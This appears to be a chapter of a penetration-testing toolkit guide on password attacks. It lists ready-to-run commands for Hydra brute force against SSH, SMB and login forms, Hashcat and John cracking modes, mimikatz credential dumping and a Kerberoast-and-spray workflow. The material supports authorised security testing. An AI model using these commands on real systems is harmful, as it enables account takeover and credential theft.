# 12. Password Attacks & Cracking

Online attacks (careful, rate-limited) vs offline cracking (unlimited speed).
Installed by `install.sh` category `cracking` (wordlists via `wordlists`).

## Core — online brute force

### Hydra `[CORE]`
The online brute forcer: 50+ protocols (SSH, FTP, HTTP forms, RDP, SMB, MySQL…).

```bash
hydra -l admin -P rockyou.txt ssh://10.0.0.5 -t 4
hydra -L users.txt -p 'SomePass' 10.0.0.0/24 smb
hydra -l admin -P wordlist.txt 10.0.0.5 http-post-form "/login:user=^USER^&pass=^PASS^:F=incorrect"
```
*Install:* apt `hydra` (+ `xhydra` GUI).

## Core — offline cracking

### John the Ripper `[CORE]`
CPU cracking + the format converter of record (`*-to-john` scripts).

```bash
john --wordlist=rockyou.txt hashes.txt
john --format=NT hashes.txt
zip2john file.zip > zip.hash && john zip.hash
ssh2john id_rsa > ssh.hash && john ssh.hash
john --show hashes.txt
```
*Install:* apt `john`.

### Hashcat `[CORE]`
GPU cracking — world's fastest. Know your mode numbers.

```bash
hashcat -m 0   hashes.txt rockyou.txt           # MD5
hashcat -m 1000 hashes.txt rockyou.txt          # NTLM
hashcat -m 5600 hashes.txt rockyou.txt          # NetNTLMv2 (Responder)
hashcat -m 13100 hashes.txt rockyou.txt         # Kerberoast TGS
hashcat -m 22000 hashes.txt rockyou.txt         # WPA2
hashcat -m 1000 hashes.txt rockyou.txt -r rules/best64.rule
hashcat -m 1000 hashes.txt --stdout -a 3 '?u?l?l?l?l?d?d'   # mask attack
```
*Install:* apt `hashcat`. On WSL: GPU cracking works only with Windows GPU drivers + WSL2 CUDA support; CPU mode otherwise.

## Core — wordlist generation

| Tool | Purpose | Example |
|---|---|---|
| **CeWL** `[CORE]` | Wordlist from target's website | `cewl -d 2 -m 6 -w target-words.txt https://target.com` |
| **Crunch** `[CORE]` | Pattern-based wordlists | `crunch 8 8 -t pass@@%% -o list.txt` |
| **CUPP** | Personalized wordlist from OSINT | birthdays, pet names, etc. |
| **kwprocessor** | Keyboard-walk generation | `kwp basechars/full.base keymaps/en-us.keymap routes/2-to-10-max-3-direction-changes.route` |

## Core — hash identification & lists

| Tool | Purpose | Example |
|---|---|---|
| **hashid / Name-That-Hash** `[CORE]` | Identify hash types | `nth -t '$6$xyz...'` → shows John/hashcat modes |
| **rockyou.txt + SecLists** `[CORE]` | The essential lists | `/usr/share/wordlists/rockyou.txt` |

## Situational / niche

| Tool | Purpose |
|---|---|
| **Ncrack** | Fast network auth cracker (RDP/SSH) |
| **Medusa** | Parallel network login brute forcer |
| **Crowbar** | RDP/SSH-key/VNC brute forcing |
| **Patator** | Multipurpose brute forcer (very scriptable) |
| **Pipal** | Analyze a cracked corpus: patterns, lengths, top-N |
| **ophcrack** | Rainbow-table LM/NTLM cracking |
| **gpp-decrypt** | Decrypt Group Policy Preferences `cpassword` values |
| **mimikatz** `[CORE]` | Windows credential dumping post-exploitation — `sekurlsa::logonpasswords`, `lsadump::sam`, `lsadump::dcsync` (binaries in `~/pentest-tools/mimikatz`) |

## Typical workflow

```bash
# captured NTLMv2 from Responder
hashcat -m 5600 responder-hashes.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# kerberoasted TGS
GetUserSPNs.py corp/user:pass -request -output-format hashcat
hashcat -m 13100 spns.txt rockyou.txt

# spraying with cracked creds
crackmapexec smb 10.0.0.0/24 -u users.txt -p cracked.txt --continue-on-success
```
